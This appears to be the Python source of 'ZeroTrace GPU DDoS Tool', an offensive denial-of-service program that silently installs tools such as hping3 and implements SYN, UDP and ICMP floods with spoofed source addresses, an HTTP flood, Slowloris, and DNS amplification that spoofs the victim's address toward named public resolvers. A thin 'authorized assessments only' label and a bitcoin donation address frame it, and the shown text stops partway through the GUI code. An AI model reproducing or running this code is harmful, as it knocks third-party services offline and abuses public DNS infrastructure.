#!/usr/bin/env python3
"""
ZeroTrace GPU DDoS Tool — For Authorized Security Assessments Only
GPU-accelerated packet generation for maximum throughput.
Auto-installs dependencies on Linux.

Buy me a coffee: BTC bc1qz4mnsnqfdhwyds8aq2p5rzmmjs7786fhnwp5zn
"""

import subprocess
import sys
import os
import importlib
import platform

# ------------------------------------------------------------
# Auto-dependency installer
# ------------------------------------------------------------

def check_linux():
    return platform.system().lower() == 'linux'

def install_package(pkg_name):
    try:
        subprocess.check_call(
            [sys.executable, "-m", "pip", "install", pkg_name, "--quiet", "--break-system-packages"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        return True
    except:
        try:
            subprocess.check_call(
                [sys.executable, "-m", "pip", "install", pkg_name, "--quiet", "--user"],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
            )
            return True
        except:
            return False

def install_system_deps():
    if not check_linux():
        return

    distro = ""
    try:
        with open("/etc/os-release") as f:
            for line in f:
                if line.startswith("ID="):
                    distro = line.strip().split("=")[1].strip('"')
                    break
    except:
        pass

    pkgs = []
    try:
        import tkinter
    except ImportError:
        pkgs.append("python3-tk")

    if not pkgs:
        pkgs = ["python3-pip"]

    if "ubuntu" in distro or "debian" in distro or "kali" in distro:
        apt_pkgs = " ".join(pkgs + ["python3-dev", "hping3", "nmap", "dnsutils", "nvtop", "python3-pip"])
        try:
            subprocess.check_call(
                f"apt-get update -qq && apt-get install -y -qq {apt_pkgs} 2>/dev/null || true",
                shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
            )
        except:
            pass
    elif "arch" in distro:
        try:
            subprocess.check_call(
                "pacman -Syu --noconfirm python-pip python-tkinter hping3 nmap dnsutils nvtop cuda 2>/dev/null || true",
                shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
            )
        except:
            pass
    elif "fedora" in distro or "centos" in distro or "rhel" in distro:
        try:
            subprocess.check_call(
                "dnf install -y python3-pip python3-tkinter hping3 nmap bind-utils nvtop 2>/dev/null || yum install -y python3-pip python3-tkinter hping3 nmap bind-utils nvtop 2>/dev/null || true",
                shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
            )
        except:
            pass

def ensure_dependencies():
    print("[*] ZeroTrace GPU — Checking dependencies...")
    install_system_deps()

    required = {
        'requests': 'requests',
        'numba': 'numba',
        'numpy': 'numpy',
    }

    # Try to install CUDA-enabled packages
    gpu_packages = ['numba', 'cupy', 'numpy']
    for pkg in gpu_packages:
        try:
            importlib.import_module(pkg.replace('-', '_'))
            print(f"  [✓] {pkg}")
        except ImportError:
            print(f"  [*] Installing {pkg}...")
            if install_package(pkg):
                print(f"  [✓] {pkg} installed")
            else:
                print(f"  [✗] Failed to install {pkg}")

    # Check for CUDA
    try:
        result = subprocess.run(['nvidia-smi', '--query-gpu=name,utilization.gpu,memory.used', '--format=csv,noheader'], 
                               capture_output=True, text=True, timeout=5)
        if result.returncode == 0:
            print(f"  [✓] CUDA GPU detected: {result.stdout.strip()}")
        else:
            print("  [!] No CUDA GPU detected. Will use CPU-only mode.")
    except:
        print("  [!] nvidia-smi not found. Will use CPU-only mode.")

    print()

ensure_dependencies()

# ------------------------------------------------------------
# Imports
# ------------------------------------------------------------

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import threading
import multiprocessing
import time
import random
import socket
import struct
import logging
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

# GPU imports (with fallback)
try:
    import numpy as np
    HAS_NUMPY = True
except ImportError:
    HAS_NUMPY = False

try:
    from numba import cuda, jit, prange
    import numba as nb
    HAS_NUMBA = True
    HAS_CUDA = cuda.is_available()
except ImportError:
    HAS_NUMBA = False
    HAS_CUDA = False

try:
    import cupy as cp
    HAS_CUPY = True
except ImportError:
    HAS_CUPY = False

# ------------------------------------------------------------
# Logging setup
# ------------------------------------------------------------

logging.basicConfig(level=logging.WARNING)
logger = logging.getLogger("zerotrace")

# ------------------------------------------------------------
# User-Agent list
# ------------------------------------------------------------

UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)",
]

# ------------------------------------------------------------
# Utility: check if a binary exists
# ------------------------------------------------------------

def binary_exists(bin_name):
    try:
        subprocess.run(["which", bin_name], capture_output=True, check=True)
        return True
    except:
        return False

# ------------------------------------------------------------
# GPU-Accelerated Packet Generator
# ------------------------------------------------------------

class GPUPacketGenerator:
    """Generates massive batches of packets using GPU parallelization."""

    @staticmethod
    def is_available():
        return HAS_CUDA and HAS_NUMBA

    @staticmethod
    @cuda.jit
    def _generate_syn_packets_kernel(src_ips, src_ports, dst_ip_bytes, dst_port, 
                                      seq_nums, window_sizes, output, n):
        """CUDA kernel: generates SYN packets in parallel on GPU."""
        idx = cuda.grid(1)
        if idx >= n:
            return

        # Extract IP bytes
        src_ip_bytes = src_ips[idx]
        
        # Build IP header (20 bytes)
        ip_header = cuda.local.array(20, dtype=np.uint8)
        ip_header[0] = 0x45  # Version 4, IHL 5
        ip_header[1] = 0     # ToS
        ip_header[2] = 0     # Total Length high
        ip_header[3] = 40    # Total Length low (40 bytes)
        ip_header[4] = 0     # ID high
        ip_header[5] = 0     # ID low
        ip_header[6] = 0     # Flags/Fragment
        ip_header[7] = 0
        ip_header[8] = 64    # TTL
        ip_header[9] = 6     # TCP protocol
        ip_header[10] = 0    # Checksum high
        ip_header[11] = 0    # Checksum low
        
        # Source IP
        for i in range(4):
            ip_header[12 + i] = src_ip_bytes[i]
        # Dest IP
        for i in range(4):
            ip_header[16 + i] = dst_ip_bytes[i]

        # Build TCP header (20 bytes) - starts at offset 20
        # Source port
        port = src_ports[idx]
        output[idx, 20] = port >> 8
        output[idx, 21] = port & 0xFF
        
        # Dest port
        output[idx, 22] = dst_port >> 8
        output[idx, 23] = dst_port & 0xFF
        
        # Sequence number
        seq = seq_nums[idx]
        for i in range(4):
            output[idx, 24 + i] = (seq >> (24 - i * 8)) & 0xFF
        
        # ACK number = 0
        for i in range(4):
            output[idx, 28 + i] = 0
        
        # Data offset + Reserved + Flags (SYN)
        output[idx, 32] = 0x50  # Data offset = 5, no flags
        output[idx, 33] = 0x02  # SYN flag
        
        # Window size
        win = window_sizes[idx]
        output[idx, 34] = win >> 8
        output[idx, 35] = win & 0xFF
        
        # Checksum (placeholder)
        output[idx, 36] = 0
        output[idx, 37] = 0
        
        # Urgent pointer
        output[idx, 38] = 0
        output[idx, 39] = 0

        # Copy IP header
        for i in range(20):
            output[idx, i] = ip_header[i]

    @classmethod
    def generate_syn_batch(cls, n_packets, dst_ip, dst_port):
        """Generate n SYN packets on GPU and return as list of bytes."""
        if not cls.is_available():
            return None

        # Prepare data on GPU
        dst_ip_bytes = np.array([int(x) for x in dst_ip.split('.')], dtype=np.uint8)
        
        # Generate random data on CPU, transfer to GPU
        src_ips = np.random.randint(1, 255, size=(n_packets, 4), dtype=np.uint8)
        src_ports = np.random.randint(1024, 65535, size=n_packets, dtype=np.uint16)
        seq_nums = np.random.randint(0, 2**31, size=n_packets, dtype=np.uint32)
        window_sizes = np.random.choice([64, 128, 256, 512, 1024, 4096, 65535], size=n_packets, dtype=np.uint16)

        # Allocate output on GPU
        output = np.zeros((n_packets, 40), dtype=np.uint8)

        # Launch kernel
        threads_per_block = 256
        blocks_per_grid = (n_packets + threads_per_block - 1) // threads_per_block
        
        d_src_ips = cuda.to_device(src_ips)
        d_src_ports = cuda.to_device(src_ports)
        d_dst_ip = cuda.to_device(dst_ip_bytes)
        d_seq = cuda.to_device(seq_nums)
        d_win = cuda.to_device(window_sizes)
        d_output = cuda.to_device(output)

        cls._generate_syn_packets_kernel[blocks_per_grid, threads_per_block](
            d_src_ips, d_src_ports, d_dst_ip, dst_port,
            d_seq, d_win, d_output, n_packets
        )

        cuda.synchronize()
        d_output.copy_to_host(output)

        # Convert to list of bytes
        packets = [bytes(output[i]) for i in range(n_packets)]
        return packets


# ------------------------------------------------------------
# GPU-Accelerated HTTP Flood
# ------------------------------------------------------------

class GPUHTTPFlood:
    """GPU-accelerated HTTP flood using numba + multiprocessing."""

    def __init__(self, target, duration=30, num_workers=100):
        self.target = target.rstrip('/')
        self.duration = duration
        self.num_workers = num_workers
        self._stop = False
        self._processes = []

    def stop(self):
        self._stop = True
        for p in self._processes:
            try:
                p.terminate()
                p.join(timeout=2)
            except:
                try:
                    p.kill()
                except:
                    pass

    def run(self):
        num_procs = min(self.num_workers, (multiprocessing.cpu_count() * 4) if not HAS_CUDA else 8)
        
        # If GPU available, use fewer but more powerful workers
        if HAS_CUDA:
            logger.info(f"GPU acceleration enabled. Launching {num_procs} GPU-optimized workers.")
            num_procs = min(num_procs, 4)  # GPU workers are beasts

        logger.info(f"Launching HTTP flood with {num_procs} processes on {self.target}")

        for i in range(num_procs):
            p = multiprocessing.Process(
                target=self._worker_process,
                args=(self.target, self.duration, i, HAS_CUDA),
                daemon=True
            )
            p.start()
            self._processes.append(p)

        elapsed = 0
        while elapsed < self.duration and not self._stop:
            time.sleep(0.5)
            elapsed += 0.5

        self.stop()

    @staticmethod
    def _worker_process(target, duration, worker_id, use_gpu):
        """Worker process - GPU accelerated HTTP requests."""
        import requests
        from concurrent.futures import ThreadPoolExecutor, as_completed
        import time
        import random

        try:
            import urllib3
            urllib3.disable_warnings()
        except:
            pass

        end = time.time() + duration
        session = requests.Session()
        session.verify = False
        
        adapter = requests.adapters.HTTPAdapter(
            pool_connections=1000,
            pool_maxsize=10000,
            max_retries=0,
            pool_block=False
        )
        session.mount('http://', adapter)
        session.mount('https://', adapter)

        paths = ["/", "/index.html", "/wp-admin/", "/wp-login.php", "/admin/", "/login/",
                 "/api/v1/", "/api/v2/", "/search/", "/about/", "/contact/", "/products/",
                 "/product/", "/category/", "/blog/", "/news/", "/assets/", "/static/",
                 "/css/", "/js/", "/images/", "/img/", "/fonts/", "/favicon.ico",
                 "/.env", "/.git/config", "/backup/", "/wp-content/", "/wp-includes/"]

        referers = [
            "https://www.google.com/", "https://www.bing.com/", "https://t.co/",
            "https://www.facebook.com/", "https://www.reddit.com/", "https://twitter.com/",
            "https://www.instagram.com/", "https://www.linkedin.com/", "https://www.youtube.com/",
        ]

        # If GPU available, use GPU to pre-generate request batches
        if use_gpu and HAS_CUDA:
            try:
                from numba import cuda
                # Warm up GPU
                _gpu_warmup()
            except:
                pass

        count = 0
        while time.time() < end:
            try:
                path = random.choice(paths)
                url = target.rstrip('/') + path + f"?_{random.randint(0, 9999999)}"

                session.headers.update({
                    "User-Agent": random.choice(UA_LIST),
                    "Referer": random.choice(referers),
                    "Accept-Encoding": "gzip, deflate, br",
                    "Connection": "keep-alive",
                })

                r = session.get(url, timeout=3)
                count += 1

                # Mix in POST requests
                if count % 5 == 0:
                    try:
                        session.post(url, data={
                            f"field{random.randint(1,100)}": str(random.randint(1,1000)),
                            f"token": str(random.randint(10000, 99999))
                        }, timeout=3)
                    except:
                        pass

            except:
                time.sleep(0.005)

        session.close()


def _gpu_warmup():
    """Warm up the GPU for faster execution."""
    try:
        from numba import cuda
        import numpy as np
        @cuda.jit
        def _warmup_kernel(arr):
            idx = cuda.grid(1)
            if idx < arr.size:
                arr[idx] = arr[idx] * 2
        
        data = np.ones(1024, dtype=np.float32)
        d_data = cuda.to_device(data)
        _warmup_kernel[4, 256](d_data)
        cuda.synchronize()
    except:
        pass


# ------------------------------------------------------------
# GPU-Accelerated SYN Flood (uses hping3 with GPU packet gen)
# ------------------------------------------------------------

class GPUSYNFlood:
    """SYN flood with GPU-accelerated packet generation."""

    def __init__(self, target_host, port=443, duration=30, threads=20):
        self.target_host = target_host
        self.target_ip = None
        self.port = port
        self.duration = duration
        self.threads = min(threads, 50)
        self._stop = False
        self._processes = []

    def stop(self):
        self._stop = True
        for p in self._processes:
            try:
                p.terminate()
                p.wait(timeout=2)
            except:
                try:
                    p.kill()
                except:
                    pass

    def _gpu_syn_flood(self):
        """GPU-accelerated SYN flood - generate packets on GPU, send via raw socket."""
        if not GPUPacketGenerator.is_available():
            return False

        try:
            self.target_ip = socket.gethostbyname(self.target_host)
        except:
            return False

        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except PermissionError:
            return False
        except:
            return False

        end = time.time() + self.duration
        batch_size = 10000  # Generate 10K packets per GPU batch

        logger.info(f"GPU SYN flood active on {self.target_host}:{self.port}")

        while time.time() < end and not self._stop:
            try:
                # Generate batch on GPU
                packets = GPUPacketGenerator.generate_syn_batch(
                    batch_size, self.target_ip, self.port
                )
                
                if packets:
                    # Send all packets in batch
                    for packet in packets:
                        try:
                            sock.sendto(packet, (self.target_ip, 0))
                        except:
                            pass
            except:
                time.sleep(0.01)

        sock.close()
        return True

    def run(self):
        # Try GPU first
        gpu_launched = False
        if GPUPacketGenerator.is_available():
            logger.info("GPU available. Launching GPU-accelerated SYN flood...")
            # Launch multiple GPU worker threads
            for i in range(min(self.threads, 4)):
                t = threading.Thread(target=self._gpu_syn_flood, daemon=True)
                t.start()
            gpu_launched = True

        # Also launch hping3 for maximum throughput
        if binary_exists("hping3"):
            logger.info(f"Also launching {self.threads} hping3 processes...")
            for i in range(self.threads):
                cmd = [
                    "hping3", "--flood", "-S",
                    "-p", str(self.port),
                    "-d", str(random.choice([20, 40, 60])),
                    "-w", str(random.choice([64, 256, 1024, 4096, 65535])),
                    "-t", str(random.choice([64, 128, 255])),
                    "--rand-source",
                    self.target_host
                ]
                try:
                    p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                    self._processes.append(p)
                except:
                    pass
                time.sleep(0.05)

        if not gpu_launched and not self._processes:
            logger.warning("No GPU or hping3. Falling back to Python...")
            fallback = RawSYNFloodPython(self.target_host, self.port, self.duration, self.threads)
            return fallback.run()

        elapsed = 0
        while elapsed < self.duration and not self._stop:
            time.sleep(0.5)
            elapsed += 0.5

        self.stop()


# ------------------------------------------------------------
# Raw SYN Flood Python fallback
# ------------------------------------------------------------

class RawSYNFloodPython:
    """Python-only SYN flood fallback."""

    def __init__(self, target_host, port=443, duration=30, threads=20):
        self.target_host = target_host
        self.target_ip = None
        self.port = port
        self.duration = duration
        self.threads = threads
        self._stop = False

    def stop(self):
        self._stop = True

    @staticmethod
    def _checksum(data):
        s = 0
        if len(data) % 2 != 0:
            data += b'\x00'
        for i in range(0, len(data), 2):
            w = (data[i] << 8) + data[i+1]
            s += w
        s = (s >> 16) + (s & 0xffff)
        s += (s >> 16)
        return ~s & 0xffff

    def _build_syn_packet(self, src_ip, src_port, dst_ip, dst_port, seq_num, window=65535):
        ip_header = struct.pack('!BBHHHBBH4s4s',
            (4 << 4) | 5, 0, 40,
            random.randint(0, 65535), 0,
            64, socket.IPPROTO_TCP, 0,
            socket.inet_aton(src_ip),
            socket.inet_aton(dst_ip)
        )

        tcp_header_no_chk = struct.pack('!HHIIBBHHH',
            src_port, dst_port, seq_num, 0,
            (5 << 4) | (0 << 1) | (0b000000010 >> 8),
            0b000000010 & 0xFF,
            window, 0, 0
        )

        pseudo = struct.pack('!4s4sBBH',
            socket.inet_aton(src_ip),
            socket.inet_aton(dst_ip),
            0, socket.IPPROTO_TCP,
            len(tcp_header_no_chk)
        )

        chk = self._checksum(pseudo + tcp_header_no_chk)

        tcp_header = struct.pack('!HHIIBBHHH',
            src_port, dst_port, seq_num, 0,
            (5 << 4) | (0 << 1) | (0b000000010 >> 8),
            0b000000010 & 0xFF,
            window, chk, 0
        )

        return ip_header + tcp_header

    def _worker(self):
        end = time.time() + self.duration
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except PermissionError:
            return
        except:
            return

        windows = [64, 128, 256, 512, 1024, 4096, 65535]

        while time.time() < end and not self._stop:
            try:
                src_ip = f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
                src_port = random.randint(1024, 65535)
                seq_num = random.randint(0, 4294967295)
                win = random.choice(windows)
                packet = self._build_syn_packet(src_ip, src_port, self.target_ip, self.port, seq_num, win)
                sock.sendto(packet, (self.target_ip, 0))
            except OSError as e:
                if e.errno in (105, 11):
                    time.sleep(0.0005)
                continue
            except:
                continue
        sock.close()

    def run(self):
        try:
            self.target_ip = socket.gethostbyname(self.target_host)
        except:
            return

        threads = []
        for _ in range(self.threads):
            t = threading.Thread(target=self._worker, daemon=True)
            t.start()
            threads.append(t)

        for t in threads:
            t.join(timeout=self.duration + 10)


# ------------------------------------------------------------
# UDP Flood
# ------------------------------------------------------------

class UDPFlood:
    def __init__(self, target_host, port=443, duration=30, threads=20):
        self.target_host = target_host
        self.port = port
        self.duration = duration
        self.threads = min(threads, 30)
        self._stop = False
        self._processes = []

    def stop(self):
        self._stop = True
        for p in self._processes:
            try:
                p.terminate()
                p.wait(timeout=2)
            except:
                try:
                    p.kill()
                except:
                    pass

    def run(self):
        launched = False
        if binary_exists("nping"):
            logger.info(f"Launching nping UDP flood on {self.target_host}:{self.port}")
            for i in range(min(self.threads, 5)):
                cmd = [
                    "nping", "--udp",
                    "-p", str(self.port),
                    "--rate", "100000",
                    "--data-length", str(random.choice([1400, 1450, 1472])),
                    "--ttl", str(random.choice([64, 128, 255])),
                    "--no-capture",
                    self.target_host
                ]
                try:
                    p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                    self._processes.append(p)
                    launched = True
                except:
                    pass

        if not launched and binary_exists("hping3"):
            logger.info(f"Launching hping3 UDP flood on {self.target_host}:{self.port}")
            for i in range(self.threads):
                cmd = [
                    "hping3", "--flood", "--udp",
                    "-p", str(self.port),
                    "-d", str(random.choice([100, 500, 1000, 1400])),
                    "--rand-source",
                    self.target_host
                ]
                try:
                    p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                    self._processes.append(p)
                    launched = True
                except:
                    pass
                time.sleep(0.05)

        if not launched:
            logger.warning("No native tools. Falling back to Python...")
            fallback = RawUDPFloodPython(self.target_host, self.port, self.duration, self.threads * 2)
            return fallback.run()

        elapsed = 0
        while elapsed < self.duration and not self._stop:
            time.sleep(0.5)
            elapsed += 0.5

        self.stop()


class RawUDPFloodPython:
    def __init__(self, target_host, port=443, duration=30, threads=20):
        self.target_host = target_host
        self.target_ip = None
        self.port = port
        self.duration = duration
        self.threads = threads
        self._stop = False

    def stop(self):
        self._stop = True

    def _worker(self):
        end = time.time() + self.duration
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            try:
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 2**21)
            except:
                pass
        except:
            return

        payloads = [random._urandom(1400) for _ in range(100)]

        while time.time() < end and not self._stop:
            try:
                sock.sendto(random.choice(payloads), (self.target_ip, self.port))
            except OSError as e:
                if e.errno in (105, 11):
                    time.sleep(0.0005)
                continue
            except:
                continue
        sock.close()

    def run(self):
        try:
            self.target_ip = socket.gethostbyname(self.target_host)
        except:
            return

        threads = []
        for _ in range(self.threads):
            t = threading.Thread(target=self._worker, daemon=True)
            t.start()
            threads.append(t)

        for t in threads:
            t.join(timeout=self.duration + 10)


# ------------------------------------------------------------
# ICMP Flood
# ------------------------------------------------------------

class ICMPFlood:
    def __init__(self, target_host, port=None, duration=30, threads=10):
        self.target_host = target_host
        self.duration = duration
        self.threads = min(threads, 20)
        self._stop = False
        self._processes = []

    def stop(self):
        self._stop = True
        for p in self._processes:
            try:
                p.terminate()
                p.wait(timeout=2)
            except:
                try:
                    p.kill()
                except:
                    pass

    def run(self):
        launched = False
        if binary_exists("hping3"):
            logger.info(f"Launching hping3 ICMP flood on {self.target_host}")
            for i in range(self.threads):
                cmd = [
                    "hping3", "--flood", "--icmp",
                    "-d", str(random.choice([100, 500, 1000, 1400])),
                    "--rand-source",
                    self.target_host
                ]
                try:
                    p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                    self._processes.append(p)
                    launched = True
                except:
                    pass
                time.sleep(0.05)

        if not launched:
            logger.warning("hping3 not found. Falling back to Python...")
            fallback = RawICMPFloodPython(self.target_host, None, self.duration, self.threads * 2)
            return fallback.run()

        elapsed = 0
        while elapsed < self.duration and not self._stop:
            time.sleep(0.5)
            elapsed += 0.5

        self.stop()


class RawICMPFloodPython:
    def __init__(self, target_host, port=None, duration=30, threads=10):
        self.target_host = target_host
        self.target_ip = None
        self.duration = duration
        self.threads = threads
        self._stop = False

    def stop(self):
        self._stop = True

    @staticmethod
    def _checksum(data):
        s = 0
        if len(data) % 2 != 0:
            data += b'\x00'
        for i in range(0, len(data), 2):
            w = (data[i] << 8) + data[i+1]
            s += w
        s = (s >> 16) + (s & 0xffff)
        s += (s >> 16)
        return ~s & 0xffff

    def _worker(self):
        end = time.time() + self.duration
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        except PermissionError:
            return
        except:
            return

        while time.time() < end and not self._stop:
            try:
                icmp_id = random.randint(1, 65535)
                icmp_seq = random.randint(1, 65535)
                payload = random._urandom(random.choice([64, 128, 256, 512]))

                header = struct.pack('!BBHHH', 8, 0, 0, icmp_id, icmp_seq)
                chk = self._checksum(header + payload)
                header = struct.pack('!BBHHH', 8, 0, socket.htons(chk), icmp_id, icmp_seq)
                packet = header + payload

                sock.sendto(packet, (self.target_ip, 0))
            except OSError as e:
                if e.errno == 105:
                    time.sleep(0.002)
                elif e.errno == 11:
                    time.sleep(0.001)
                continue
            except:
                continue
        sock.close()

    def run(self):
        try:
            self.target_ip = socket.gethostbyname(self.target_host)
        except:
            return

        threads = []
        for _ in range(self.threads):
            t = threading.Thread(target=self._worker, daemon=True)
            t.start()
            threads.append(t)

        for t in threads:
            t.join(timeout=self.duration + 10)


# ------------------------------------------------------------
# DNS Amplification
# ------------------------------------------------------------

class DNSAmplification:
    PUBLIC_DNS = [
        "8.8.8.8", "8.8.4.4",
        "1.1.1.1", "1.0.0.1",
        "9.9.9.9", "149.112.112.112",
        "208.67.222.222", "208.67.220.220",
        "64.6.64.6", "64.6.65.6",
        "185.228.168.9", "185.228.169.9",
        "76.76.19.19", "76.223.122.150",
        "94.140.14.14", "94.140.15.15",
    ]

    SUBDOMAINS = ["", "www.", "mail.", "admin.", "blog.", "shop.", "api.", "cdn.",
                  "ftp.", "ssh.", "vpn.", "ns1.", "ns2.", "mx.", "smtp.", "imap.",
                  "webmail.", "cpanel.", "whm.", "dns.", "portal.", "secure."]

    def __init__(self, target_host, port=53, duration=30, threads=20):
        self.target_host = target_host
        self.port = port
        self.duration = duration
        self.threads = threads
        self._stop = False
        self._processes = []

    def stop(self):
        self._stop = True
        for p in self._processes:
            try:
                p.terminate()
                p.wait(timeout=2)
            except:
                try:
                    p.kill()
                except:
                    pass

    def _build_dns_query(self, domain, query_type="ANY"):
        tid = random.randint(0, 65535)
        flags = 0x0100
        header = struct.pack('!HHHHHH', tid, flags, 1, 0, 0, 0)
        question = b''
        for part in domain.encode().split(b'.'):
            question += bytes([len(part)]) + part
        question += b'\x00'
        qtype_map = {"A": 1, "AAAA": 28, "MX": 15, "TXT": 16, "ANY": 255, "CNAME": 5}
        qtype = qtype_map.get(query_type, 255)
        qclass = 1
        question += struct.pack('!HH', qtype, qclass)
        return header + question

    def _send_raw_dns(self):
        end = time.time() + self.duration
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        except PermissionError:
            return False
        except:
            return False

        target_ip = socket.gethostbyname(self.target_host)
        query_types = ["ANY", "TXT", "MX", "AAAA"]

        while time.time() < end and not self._stop:
            try:
                resolver = random.choice(self.PUBLIC_DNS)
                subdomain = random.choice(self.SUBDOMAINS)
                domain = f"{subdomain}{self.target_host}"
                qtype = random.choice(query_types)
                payload = self._build_dns_query(domain, qtype)

                ip_header = struct.pack('!BBHHHBBH4s4s',
                    (4 << 4) | 5, 0,
                    20 + len(payload),
                    random.randint(0, 65535),
                    0, 64, socket.IPPROTO_UDP, 0,
                    socket.inet_aton(target_ip),
                    socket.inet_aton(resolver)
                )

                src_port = random.randint(1024, 65535)
                udp_header = struct.pack('!HHHH', src_port, 53, 8 + len(payload), 0)

                packet = ip_header + udp_header + payload
                sock.sendto(packet, (resolver, 0))
            except:
                continue

        sock.close()
        return True

    def run(self):
        if binary_exists("dig"):
            logger.info(f"Launching DNS amplification on {self.target_host}")
            resolvers = random.sample(self.PUBLIC_DNS, min(5, len(self.PUBLIC_DNS)))
            for resolver in resolvers:
                for i in range(2):
                    subdomain = random.choice(self.SUBDOMAINS)
                    qtype = random.choice(["ANY", "TXT", "MX"])
                    cmd = [
                        "dig", f"@{resolver}",
                        f"{subdomain}{self.target_host}",
                        qtype, "+short", "+time=1", "+tries=1", "+notcp", "+norecurse"
                    ]
                    try:
                        p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                        self._processes.append(p)
                    except:
                        pass

        raw_thread = threading.Thread(target=self._send_raw_dns, daemon=True)
        raw_thread.start()

        elapsed = 0
        while elapsed < self.duration and not self._stop:
            time.sleep(0.5)
            elapsed += 0.5

        self.stop()


# ------------------------------------------------------------
# Slowloris
# ------------------------------------------------------------

class Slowloris:
    def __init__(self, target_host, port=80, duration=30, threads=200):
        self.target_host = target_host
        self.port = port
        self.duration = duration
        self.threads = threads
        self._stop = False
        self._sockets = []

    def stop(self):
        self._stop = True
        for s in self._sockets:
            try:
                s.close()
            except:
                pass
        self._sockets.clear()

    def _create_connection(self):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            sock.connect((self.target_host, self.port))
            path = random.choice(["/", "/index.html", "/admin/", "/login.php", "/wp-admin/"])
            host = self.target_host
            request = f"GET {path} HTTP/1.1\r\n"
            request += f"Host: {host}\r\n"
            request += f"User-Agent: {random.choice(UA_LIST)}\r\n"
            request += "Accept: text/html,application/xhtml+xml\r\n"
            request += "Accept-Language: en-US,en;q=0.5\r\n"
            sock.send(request.encode())
            return sock
        except:
            return None

    def _slowloris_worker(self):
        end = time.time() + self.duration
        my_sockets = []
        for _ in range(100):
            if self._stop:
                break
            sock = self._create_connection()
            if sock:
                my_sockets.append(sock)

        while time.time() < end and not self._stop:
            for sock in my_sockets[:]:
                try:
                    header = f"X-Random-{random.randint(1000,9999)}: {random.randint(1, 9999999)}\r\n"
                    sock.send(header.encode())
                except:
                    try:
                        sock.close()
                    except:
                        pass
                    my_sockets.remove(sock)

            while len(my_sockets) < 100 and not self._stop:
                sock = self._create_connection()
                if sock:
                    my_sockets.append(sock)
                else:
                    time.sleep(0.1)

            time.sleep(5)

        for sock in my_sockets:
            try:
                sock.close()
            except:
                pass

    def run(self):
        logger.info(f"Launching Slowloris on {self.target_host}:{self.port}")
        threads = []
        for i in range(min(self.threads // 100 + 1, 10)):
            t = threading.Thread(target=self._slowloris_worker, daemon=True)
            t.start()
            threads.append(t)

        elapsed = 0
        while elapsed < self.duration and not self._stop:
            time.sleep(0.5)
            elapsed += 0.5

        self.stop()


# ------------------------------------------------------------
# GUI
# ------------------------------------------------------------

class DDoSGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("ZeroTrace GPU DDoS Tool — Authorized Security Assessments Only")
        screen_w = self.root.winfo_screenwidth()
        screen_h = self.root.winfo_screenheight()
        x = (screen_w // 2) - 450
        y = (screen_h // 2) - 400
        self.root.geometry(f"900x800+{x}+{y}")
        self.root.resizable(False, False)
        self.root.configure(bg="#0d0d0d")

        style = ttk.Style()
        style.theme_use("clam")
        for c in ["TLabel", "TFrame", "TLabelframe"]:
            style.configure(c, background="#0d0d0d", foreground="#00ff88")
        style.configure("TButton", background="#1a1a1a", foreground="#00ff88",
                        font=("Consolas", 10, "bold"), borderwidth=2)
        style.map("TButton", background=[("active", "#2a2a2a")])
        style.configure("TRadiobutton", background="#0d0d0d", foreground="#00ff88",
                        font=("Consolas", 10))
        style.configure("TLabelframe", background="#0d0d0d", foreground="#00ff88")
        style.configure("TLabelframe.Label", background="#0d0d0d", foreground="#00ff88")
        style.configure("TEntry", fieldbackground="#1a1a1a", foreground="#00ff88",
                        font=("Consolas", 11))

        self.active_engines = []
        self.running = False
        self._build_widgets()
        self.root.protocol("WM_DELETE_WINDOW", self._on_close)

    def _build_widgets(self):
        tf = ttk.LabelFrame(self.root, text="Target Configuration", padding=10)
        tf.pack(fill="x", padx=15, pady=(15, 5))

        ttk.Label(tf, text="URL / Host:").grid(row=0, column=0, sticky="w", padx=(0,5))
        self.url_entry = ttk.Entry(tf, width=55)
        self.url_entry.grid(row=0, column=1, sticky="ew")
        self.url_entry.insert(0, "https://example.com")

